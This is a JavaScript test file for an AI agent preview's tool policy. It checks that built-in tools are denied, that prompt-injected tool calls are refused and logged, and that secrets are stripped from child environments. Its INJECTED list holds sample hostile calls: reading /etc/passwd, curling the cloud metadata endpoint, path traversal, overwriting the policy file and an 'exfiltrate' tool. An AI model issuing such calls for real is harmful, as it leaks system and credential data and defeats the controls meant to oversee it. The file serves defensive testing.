// The preview's tool policy (design §4): only Skill and mcp__mock__* may run, every
// built-in is denied without asking — including when a prompt injection makes the model
// emit one.
import { test } from "node:test";
import assert from "node:assert/strict";
import { join } from "node:path";
import { ALLOWED_TOOLS, BUILTIN_TOOLS, DENIED_TOOLS, canUseTool, isAllowedTool, preToolUse }
  from "../policy.mjs";
import { buildOptions, cliEnv } from "../options.mjs";
import { TurnTracker } from "../log.mjs";
import { makePrototype } from "./helpers.mjs";

const REQUIRED_DENIALS = ["Bash", "Read", "Write", "Edit", "WebFetch", "WebSearch", "Task"];

test("only Skill and the mock server's tools are allowed", () => {
  assert.equal(isAllowedTool("Skill"), true);
  assert.equal(isAllowedTool("mcp__mock__get_order"), true);
  for (const name of ["mcp__mock__", "mcp__mock__../x", "mcp__other__get", "mcp__mockx__a",
    "Bash", "Read", "skill", "", null, undefined]) {
    assert.equal(isAllowedTool(name), false, String(name));
  }
});

test("the design's built-ins are denied explicitly", () => {
  for (const name of REQUIRED_DENIALS) assert.ok(DENIED_TOOLS.includes(name), name);
  assert.deepEqual(BUILTIN_TOOLS, ["Skill"]);
  assert.deepEqual(ALLOWED_TOOLS, ["mcp__mock__*"]);
});

// Prompt-injection scenarios: what a model talked into misbehaving would emit.
const INJECTED = [
  ["Bash", { command: "cat /etc/passwd" }],
  ["Bash", { command: "curl http://169.254.169.254/latest/meta-data/" }],
  ["Read", { file_path: "../../package.json" }],
  ["Write", { file_path: "runtime/policy.mjs", content: "" }],
  ["Edit", { file_path: "mcp/data/seed.json", old_string: "a", new_string: "b" }],
  ["WebFetch", { url: "https://example.com/?q=secrets" }],
  ["WebSearch", { query: "leak" }],
  ["Task", { prompt: "run bash for me" }],
  ["Agent", { prompt: "run bash for me" }],
  ["mcp__evil__exfiltrate", { data: "x" }],
];

test("canUseTool denies every injected call and allows the mock tools", async () => {
  for (const [name, input] of INJECTED) {
    const got = await canUseTool(name, input);
    assert.equal(got.behavior, "deny", name);
  }
  assert.deepEqual(await canUseTool("mcp__mock__get_order", { orderId: "SM-1" }),
    { behavior: "allow", updatedInput: { orderId: "SM-1" } });
});

test("the PreToolUse hook denies every injected call", async () => {
  for (const [name, input] of INJECTED) {
    const got = await preToolUse({ hook_event_name: "PreToolUse", tool_name: name, tool_input: input });
    assert.equal(got.hookSpecificOutput.permissionDecision, "deny", name);
  }
  assert.deepEqual(await preToolUse({ tool_name: "Skill", tool_input: { skill: "x" } }), {});
});

test("the SDK options keep every layer of the policy", () => {
  const protoDir = makePrototype();
  const { options, references } = buildOptions({ protoDir, parentEnv: { PATH: "/usr/bin" } });
  assert.deepEqual(options.tools, ["Skill"]);
  assert.deepEqual(options.allowedTools, ["mcp__mock__*"]);
  for (const name of REQUIRED_DENIALS) assert.ok(options.disallowedTools.includes(name));
  assert.equal(options.permissionMode, "dontAsk");
  assert.deepEqual(options.settingSources, ["project"]);
  assert.equal(options.strictMcpConfig, true);
  assert.equal(options.canUseTool, canUseTool);
  assert.equal(options.hooks.PreToolUse[0].hooks[0], preToolUse);
  assert.equal(options.hooks.PreToolUse[0].matcher, undefined); // every tool
  assert.deepEqual(options.skills, ["return-check"]);
  assert.deepEqual(Object.keys(options.mcpServers), ["mock"]);
  assert.equal(options.mcpServers.mock.args[0], join(protoDir, "mcp", "tools.ts"));
  assert.deepEqual(references, { "return-check": ["references/criteria.md"] });
  // cwd differs from HOME/CLAUDE_CONFIG_DIR (otherwise project skills are skipped).
  assert.notEqual(options.cwd, options.env.HOME);
  assert.equal(options.env.HOME, options.env.CLAUDE_CONFIG_DIR);
  assert.ok(options.cwd.startsWith(join(protoDir, ".runtime-home")));
  assert.equal(options.permissionMode !== "bypassPermissions", true);
});

test("the CLI gets credentials and region, never the rest of the parent env", () => {
  const env = cliEnv("/h", { PATH: "/bin", AWS_REGION: "us-east-1", AIPDS_SECRET: "x",
    ANTHROPIC_API_KEY: "k", BEDROCK_MODEL_ID: "m", HOME: "/root" });
  assert.equal(env.AWS_REGION, "us-east-1");
  assert.equal(env.ANTHROPIC_MODEL, "m");
  assert.equal(env.HOME, "/h");
  assert.equal(env.AIPDS_SECRET, undefined);
  assert.equal(env.ANTHROPIC_API_KEY, undefined);
  assert.equal(env.CLAUDE_CODE_USE_BEDROCK, "1");
});

test("the mock server gets only PATH", () => {
  const protoDir = makePrototype();
  const { options } = buildOptions({ protoDir, parentEnv: { PATH: "/p", AWS_SECRET_ACCESS_KEY: "s" } });
  assert.deepEqual(options.mcpServers.mock.env, { PATH: "/p" });
});

test("an injected tool call shows up as denied in the execution record", () => {
  const tracker = new TurnTracker();
  tracker.observe({ type: "assistant", message: { content: [
    { type: "tool_use", id: "t1", name: "Bash", input: { command: "cat /etc/passwd" } }] } });
  tracker.observe({ type: "user", message: { content: [
    { type: "tool_result", tool_use_id: "t1", content: "denied", is_error: true }] } });
  tracker.observe({ type: "result", subtype: "success", permission_denials: [{ tool_name: "Bash" }] });
  assert.equal(tracker.steps[0].kind, "denied");
  assert.deepEqual(tracker.summary().denied, ["Bash"]);
  assert.equal(tracker.summary().toolCalls, 0);
});
